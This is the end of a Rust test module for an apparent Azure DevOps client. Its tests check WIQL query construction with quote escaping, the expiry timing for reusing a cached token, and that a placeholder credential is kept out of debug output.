        let wiql = Wiql::marked(
            &[
                (
                    "Bob's type".to_owned(),
                    BTreeSet::from(["Shipped".to_owned(), "Won't do".to_owned()]),
                ),
                ("Task".to_owned(), BTreeSet::from(["Done".to_owned()])),
            ],
            "tjreview0a1b",
        );
        // Each type is open in its own states: `Shipped` closes only `Bob's type`.
        for expected in [
            "[System.Description] CONTAINS WORDS 'tjreview0a1b'",
            "AND (([System.WorkItemType] = 'Bob''s type' AND [System.State] NOT IN ('Shipped', 'Won''t do')) \
             OR ([System.WorkItemType] = 'Task' AND [System.State] NOT IN ('Done')))",
            "[System.CreatedBy] = @Me",
        ] {
            assert!(wiql.query.contains(expected), "{expected}: {}", wiql.query);
        }
    }

    #[test]
    fn a_token_is_asked_for_again_once_it_may_be_near_its_expiry() {
        let issued = Instant::now();
        let token = Token {
            secret: "secret".to_owned(),
            issued,
        };
        assert!(token.is_reusable(issued + Duration::from_mins(1)));
        assert!(!token.is_reusable(issued + TOKEN_REUSE));
        assert!(!token.is_reusable(issued + Duration::from_mins(31)));
    }

    #[test]
    fn the_credential_never_appears_in_debug_output() {
        let text = format!("{:?} {:?}", Credential::Pat("hunter2".to_owned()), boards());
        assert!(!text.contains("hunter2") && !text.contains("secret"));
    }
}
